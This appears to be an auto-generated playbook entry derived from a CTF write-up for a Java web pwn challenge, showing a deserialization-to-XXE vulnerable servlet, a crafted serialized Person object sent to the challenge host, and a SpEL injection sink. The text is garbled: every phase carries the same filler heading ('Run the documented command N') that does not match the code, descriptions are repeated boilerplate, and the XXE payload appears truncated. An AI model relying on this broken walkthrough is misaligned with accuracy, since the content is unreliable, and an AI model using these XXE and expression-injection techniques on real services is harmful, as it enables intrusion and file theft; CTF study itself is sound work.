# Exploit 300 (pwn, 300p, ? solved)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8506685D045D34AA`
> Repository: p4-team/ctf
> Original path: 2019-09-07-trendmicro-quals/exploit_300/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-09-07-trendmicro-quals/exploit_300/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 2019 09 07 Trendmicro Quals
**Difficulty:** 

## Description

Public 2019 09 07 trendmicro quals write-up for Exploit 300 (pwn, 300p, ? solved).

## Concept

Public 2019 09 07 trendmicro quals write-up for Exploit 300 (pwn, 300p, ? solved).

## Objective

Reproduce the documented solution for Exploit 300 (pwn, 300p, ? solved) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
ServletInputStream is = request.getInputStream();
CustomOIS ois = new CustomOIS(is);
Person person = (Person)ois.readObject();
ois.close();
response.getWriter().append("Sorry " + person.name + ". I cannot let you have the Flag!.");
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
int paramInt = aInputStream.readInt();
byte[] arrayOfByte = new byte[paramInt];
aInputStream.read(arrayOfByte);
ByteArrayInputStream localByteArrayInputStream = new ByteArrayInputStream(arrayOfByte);
DocumentBuilderFactory localDocumentBuilderFactory = DocumentBuilderFactory.newInstance();
localDocumentBuilderFactory.setNamespaceAware(true);
DocumentBuilder localDocumentBuilder = localDocumentBuilderFactory.newDocumentBuilder();
Document localDocument = localDocumentBuilder.parse(localByteArrayInputStream);
NodeList nodeList = localDocument.getElementsByTagName("tag");
Node node = nodeList.item(0);
this.name = node.getTextContent();
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
person name

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```java
public class Person implements Serializable {
    private static final long serialVersionUID = -559038737L;
    public String name;

    private void writeObject(java.io.ObjectOutputStream out) throws IOException {
        String payload = "]>&test;";
        out.writeInt(payload.length());
        out.write(payload.getBytes());
    }
}
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```java
public static void stage1() throws IOException {
    Person p = new Person();
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    ObjectOutputStream oos = new ObjectOutputStream(out);
    oos.writeObject(p);
    String host = "http://flagmarshal.xyz/jail";
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try {
        RestTemplate restTemplate = new RestTemplate();
        byte[] yourBytes = out.toByteArray();
        HttpEntity entity = new HttpEntity<>(yourBytes);
        ResponseEntity response = restTemplate.postForEntity(host, entity, String.class);
        System.out.println(response);
        System.out.println(response.getStatusCode());
        System.out.println(response.getBody());
    } catch (HttpServerErrorException ex) {
        System.out.println(ex.getResponseBodyAsString());
    } finally {
        try {
            bos.close();
        } catch (IOException ex) {
        }
    }
}
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```java
String nametag = request.getParameter("nametag");
String keyParam = request.getParameter("key");
String keyFileLocation = "/TMCTF2019/key";
String key = readFile(keyFileLocation, StandardCharsets.UTF_8);
if (key.contentEquals(keyParam)) {
    ExpressionParser parser = new SpelExpressionParser();
    String expString = "'" + nametag + "' == 'Marshal'";
    Expression exp = parser.parseExpression(expString);
    Boolean isMarshal = (Boolean)exp.getValue();
    if (isMarshal) {
        response.getWriter().append("Welcome Marsal");
    } else {
        response.getWriter().append("I am sorry but you cannot see the Marshal");
    }
} else {
    response.getWriter().append("Did you forget your keys Marshal?");
}
```

## Source

- Repository: `p4-team/ctf`
- Path: `2019-09-07-trendmicro-quals/exploit_300/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2019-09-07-trendmicro-quals/exploit_300/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
